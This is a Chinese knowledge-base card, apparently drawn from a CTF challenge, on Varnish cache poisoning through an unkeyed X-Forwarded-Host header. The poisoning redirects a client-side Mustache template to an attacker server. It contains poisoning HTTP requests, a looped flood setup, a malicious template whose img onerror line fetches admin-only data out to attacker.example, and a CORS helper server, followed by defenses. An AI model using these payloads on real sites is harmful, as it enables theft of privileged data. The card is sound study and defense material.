---
id: web-generic-cache-poisoning-xfh-varnish-cdn-js-mustache-template-exfil
title: Varnish 未键 X-Forwarded-Host 缓存投毒 CDN 静态 JS：把客户端 Mustache 模板源改到攻击者服务器，用模板变量把管理员专属数据带进 onerror URL 外带
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: x-forwarded-host-varnish-cache-poison-cdn-js-mustache-template-exfil
tags:
- web
- cache-poisoning
- x-forwarded-host
- varnish
- cdn
- mustache
- template-injection
- cors
- admin-bot
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1394
  verified_at: '2026-12-19T20:34:32+08:00'
  notes: '已对照原文全文核对：cdn.js 以 X-Forwarded-Host 头 fetch CDN 资源、app.js 响应头 ACAO:* / Access-Control-Allow-Headers: X-Forwarded-Host / X-Varnish / Via varnish-v4、XFH 被拼进 main.mst 模板地址、Burp Intruder Null payload 循环投毒、管理员 bot 触发 /api/report、攻击者服务器放 main.mst 并用 {{#movies}}{{ name }}{{/movies}} 经 img onerror 外带 admin_only 影片名、需返回 ACAO:* 均为原文所述（卡内域名/IP 已通用化为 target.example/attacker.example）；无来源 URL/文章 ID/比赛名/题目名/靶机名/作者名泄漏；domain=web 与 path 首段一致；原文未声明受影响版本（Varnish 仅为环境），未填 affected_versions 正确；dedup 复查 duplicate 仅自身，related 同族投毒卡机制/载体不同非同链。'
url: /docs/web/generic/cache-poisoning/web-generic-cache-poisoning-xfh-varnish-cdn-js-mustache-template-exfil/
draft: false
kb_aliases:
- X-Forwarded-Host 缓存投毒 CDN app.js
- Varnish 缓存投毒 模板替换
- 客户端 Mustache 模板 外带
- CDN 静态 JS 缓存投毒
- Mustache.render 模板变量 泄露
- Access-Control-Allow-Headers X-Forwarded-Host
---

## 一句话结论

CDN 前置 Varnish 只按 Host+路径 做缓存键、不把 `X-Forwarded-Host` 计入键，而源站生成 CDN 上的前端 JS（`/cdn/app.js`）时把 XFH 拼进了模板地址（`fetch('//<XFH>/cdn/main.mst')`）。攻击者高并发对 `GET /cdn/app.js` 发 `X-Forwarded-Host: attacker.example` 把“模板指向攻击者”的版本写进缓存；管理员 bot 访问页面后加载被投毒的 app.js，改从攻击者服务器拉取 `main.mst`，页面执行 `Mustache.render(view, user)` 渲染攻击者模板（`<img src=x onerror="fetch('http://attacker.example/?m='+'{{#movies}}{{ name }}{{/movies}}')">`），把 `/api/movies` 里 `admin_only` 的影片名（flag）渲染进 URL 并由 onerror 外带；攻击者服务器需返回 `Access-Control-Allow-Origin: *` 以满足跨源 fetch。

## 原理

- **页面如何加载 CDN 资源**：HTML 里是 `<script data-src="app.js" data-cdn="<hash>.cdn-host"></script>` 这类标签；`/cdn.js` 遍历 `document.head` 的 SCRIPT，对每个 `{cdn, src}` 执行 `fetch('//'+cdn+'/cdn/'+src, {headers:{'X-Forwarded-Host': cdn}})` → `blob()` → `URL.createObjectURL` → 插入 `<script>` 执行。也就是说 JS 是跨源 fetch 来的，且请求里显式带了 `X-Forwarded-Host: <cdn host>`。
- **CDN 响应把 XFH 当“原始主机”用**：CDN 响应带 `Access-Control-Allow-Origin: *`、`Access-Control-Allow-Headers: X-Forwarded-Host`、`X-Varnish: ...`、`Via: 1.1 varnish-v4`、`Age: ...`。源站用 `X-Forwarded-Host` 生成 app.js 中 `main.mst` 模板的绝对地址：正常为 `fetch('//<hash>.cdn-host/cdn/main.mst')`。
- **缓存键不含 XFH**：Varnish 以 Host+path 为缓存键，`X-Forwarded-Host` 是未键输入（unkeyed header）；同 URL 的后续请求不管带什么 XFH 都命中同一缓存对象。攻击者持续发 `GET /cdn/app.js` + `Host: <hash>.cdn-host` + `X-Forwarded-Host: attacker.example`，把响应中 `main.mst` 地址被改写成 `//attacker.example/cdn/main.mst` 的版本写进缓存并不断续期。
- **模板来源被劫持 → 客户端 Mustache 渲染攻击者模板**：管理员的浏览器执行被投毒的 app.js 后，`Promise.all` 里 `fetch('//attacker.example/cdn/main.mst').then(r=>r.text())` 从攻击者取模板，接着 `document.getElementById('content').innerHTML = Mustache.render(view, user)`——`view` 即攻击者模板，`user` 是 `/api/movies` 的 JSON（含 `movies` 数组与 `admin_only` 字段，管理员还有专属影片）。
- **Mustache 是一个 HTML 注入面 + 数据读取器**：模板里的 `{{#movies}}{{ name }}{{/movies}}` 会遍历 `movies` 并把每条 `name` 原样拼进 HTML；正常模板用 `{{^admin_only}}...{{/admin_only}}` 把 `admin_only: true` 的影片过滤掉，攻击者模板不写这个条件，直接把包括 `admin_only` 在内所有 `name` 拼进 `<img src=x onerror="fetch('http://attacker.example/?m='+'{{#movies}}{{ name }}{{/movies}}')">`，图片加载失败触发 onerror，浏览器带着 flag 请求攻击者服务器。
- **为什么攻击者服务器要 ACAO: ***：`fetch('//attacker.example/cdn/main.mst')` 是从页面源（app 域）发起的跨源请求，攻击者响应必须带 `Access-Control-Allow-Origin: *`，否则浏览器拒绝读取响应体，Mustache 拿不到模板（报 `No 'Access-Control-Allow-Origin' header is present`）。
- **触发管理员访问**：页面有“举报/审核”按钮，POST `/api/report`（带 recaptcha token）后管理员 bot 会访问该页面；bot 以管理员身份读取 `/api/movies`，所以 `user` 包含 `admin_only` 条目。

## 触发条件

- 站点前置 Varnish（或其他缓存）/CDN，且存在未键 header：`X-Forwarded-Host` 参与响应生成但不进缓存键（响应出现 `X-Varnish`/`Via: varnish`/`Age` 等缓存标识，且带 `Access-Control-Allow-Headers: X-Forwarded-Host` 提示）；
- CDN 上的动态生成的静态 JS 会把 `X-Forwarded-Host` 拼成子资源（模板）地址（如 `//<XFH>/cdn/main.mst`）；
- 前端用 `Mustache.render(view, user)`/`innerHTML` 把远程模板与接口 JSON 渲染进页面，模板中的变量能读接口返回的敏感字段；
- 存在会以高权限身份访问页面的管理员 bot/审核流程（或受害者会访问该页面）；
- 缓存 TTL 覆盖攻击者投毒 → 管理员访问的窗口；被投毒后的响应仍对管理员生效。

## 利用步骤

1. 看页面源码：识别 `<script data-src="..." data-cdn="...">` 这类字段，读 `/cdn.js` 确认它如何取资源（`fetch('//'+cdn+'/cdn/'+src, {headers:{'X-Forwarded-Host': cdn}})`）。
2. 直接请求 CDN 的 `/cdn/app.js`，看响应头（`Access-Control-Allow-Origin: *`、`Access-Control-Allow-Headers: X-Forwarded-Host`、`X-Varnish`、`Via: 1.1 varnish-v4`）确认前面是 Varnish；读 app.js 内容，确认其中模板地址来自 `X-Forwarded-Host`（如 `fetch('//<hash>.cdn-host/cdn/main.mst')`）。
3. 读 `/api/movies` 看到 `admin_only: true` 的条目名被隐去（如 `[REDACTED]`）；用 Burp 截响应把 `admin_only` 改 false 可知该条目存在，目标即让管理员页面把它渲染出来。
4. 验证投毒：`GET /cdn/app.js`，加 `X-Forwarded-Host: attacker.example`；随后打开页面，在 F12 Network 看到浏览器在 `GET http://attacker.example/cdn/main.mst`（即缓存的 app.js 已带攻击者域名）。
5. 用 Burp Intruder（Null payload、20 线程、无限循环）持续发 `GET /cdn/app.js` + 合法 `Host` + `X-Forwarded-Host: attacker.example`，覆盖缓存并续期。
6. 攻击者服务器上放 `main.mst`（模板），返回头加 `Access-Control-Allow-Origin: *`；模板末尾放 `<img src=x onerror="fetch('http://attacker.example/?m='+'{{#movies}}{{ name }}{{/movies}}')">`（无需 `{{^admin_only}}` 过滤）。必要时也放一份 app.js。
7. 触发管理员访问（`POST /api/report` 带 recaptcha token），等待 bot 加载页面；攻击者服务器日志出现 `GET /?m=...<管理员专属影片名>` 即得 flag。

## PoC

```http
# 1) 确认 XFH 被拼进 CDN 上的 app.js 模板地址
GET /cdn/app.js HTTP/1.1
Host: <hash>.cdn-host
X-Forwarded-Host: attacker.example
Origin: http://app.target.example
Accept: */*

# 响应头示例：
# Access-Control-Allow-Origin: *
# Access-Control-Allow-Headers: X-Forwarded-Host
# X-Varnish: 340597 4142388
# Via: 1.1 varnish-v4
# Age: 43
# 响应体示例（模板地址被改为 attacker.example）：
#   fetch(`//attacker.example/cdn/main.mst`).then(r=>r.text())
```

```text
# 2) 高并发循环投毒（Burp Intruder: Null payload, threads=20, infinite；或 curl 循环）
GET /cdn/app.js HTTP/1.1
Host: <hash>.cdn-host
X-Forwarded-Host: attacker.example
Origin: http://app.target.example
```

```html
<!-- 3) 攻击者服务器 /cdn/main.mst，响应带 Access-Control-Allow-Origin: * -->
<table class="movies"><tbody>
{{#movies}}
<tr><td>{{ name }}</td><td>{{ year }}</td><td>{{ length }}</td></tr>
{{/movies}}
</tbody></table>
<img src=x onerror="fetch('http://attacker.example/?m='+'{{#movies}}{{ name }}{{/movies}}')">
```

```python
# 4) 最小 CORS 静态服务器（读 main.mst 时返回 ACAO:*）
from http.server import HTTPServer, SimpleHTTPRequestHandler
class H(SimpleHTTPRequestHandler):
    def end_headers(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        super().end_headers()
HTTPServer(("0.0.0.0", 8000), H).serve_forever()
```

## 变体与关联

- 关联：[[web-generic-cache-poisoning-unkeyed-header-cookie-xss]]（同族“未键 XFH 拼进子资源地址 → 投毒缓存”，但那是主页 HTML 的 `<script src>` 直接指向 attacker 的 tracking.js；本卡是 CDN 上的 app.js 被投毒后把前端模板地址改到 attacker，再由 Mustache 渲染做数据外带）、[[web-generic-cache-poisoning-unkeyed-host-dom-json-innerhtml-xss]]（未键 XFH → fetch 攻击者 JSON（CORS *）→ innerHTML 注入；本卡是 fetch 攻击者 Mustache 模板 → Mustache.render → 模板变量读 admin 字段外带，载体是模板而非 JSON）、[[web-generic-cache-poisoning-multi-header-scheme-host-redirect-js]]（X-Forwarded-Scheme+XFH 组合 301 投毒 tracking.js）、[[web-generic-cache-poisoning-host-header-ambiguous-request]]。
- 关联：[[web-generic-ssti-ruby-mustache-method-chain-constantize-activerecord]]（服务端 Mustache 注入；本卡是浏览器端 `Mustache.render(view, user)`，模板由攻击者控制时无转义地拼 HTML 并用 `{{#movies}}{{ name }}{{/movies}}` 读数据）、[[web-generic-xss-admin-bot-page-source-html-comment-hidden-api-discovery]]、[[web-generic-xss-profile-review-blind-cookie-replay-admin]]（管理员 bot 审核触发路径）、[[web-generic-xss-data-exfiltration-jsonp-image-beacon-multi-channel]]（外带通道：img onerror fetch 带数据）。
- 变体：投毒负载不一定是模板地址——凡是 XFH 出现在 JS 里的 `fetch`/`importScripts`/CDN 前缀/API base URL，都可换成攻击者域；攻击者返回的 JS 可直接执行 XSS 或继续劫持模板。
- 变体：缓存键遗漏的输入也可能是 `X-Forwarded-Scheme`、`X-Host`、未键查询参数等；除高并发抢写外，若缓存 TTL 长，一次写入即可长期生效，注意用随机查询串避开自污染。
- 前置条件边界：CDN 响应不带 `Access-Control-Allow-Origin: *` 时，跨源 fetch 模板的读 body 会被浏览器拦截；攻击者服务器不返回 ACAO 时同样失败。若 Mustache 渲染结果被 DOMPurify 等净化，`<img onerror>` 不可用，可改为模板变量拼接到 `src`/`href` 等属性的外带信道。

## 检测与防御

- 缓存层：把参与响应生成的头（至少 `X-Forwarded-Host` 及一切自定义 `X-*`）加入缓存键，未识别头请求直接绕过缓存或返回 `Vary`；CDN 回源时清洗/重写 `X-Forwarded-Host` 为已知 Host。
- 应用层：源站不要信任客户端传来的 `X-Forwarded-Host` 生成资源/模板/链接地址，改用配置的常量 base URL；前端不要从跨源远程 fetch 的模板 + `Mustache.render`/`innerHTML` 渲染（模板与数据同源打包发布，必要时用 SRI）；敏感字段（admin_only 等）在服务端按权限裁剪后再下发，不给管理员以外的响应带 flag 字段。
- 防御：管理员 bot 单独域名/无凭据访问审核页面；给管理员接口加 CSRF/Origin 校验；CSP 限制脚本和 connect 源。
- 检测：缓存响应中 `app.js`/HTML 出现非官方域名的引用或 `fetch('//<未知域>`；短时间大量 `GET /cdn/app.js` 带不同 `X-Forwarded-Host` 的请求伴随缓存 miss→hit；管理员 bot 浏览器向外部域发起 `?m=...` 的请求（含异常查询串）或加载非白名单域脚本。
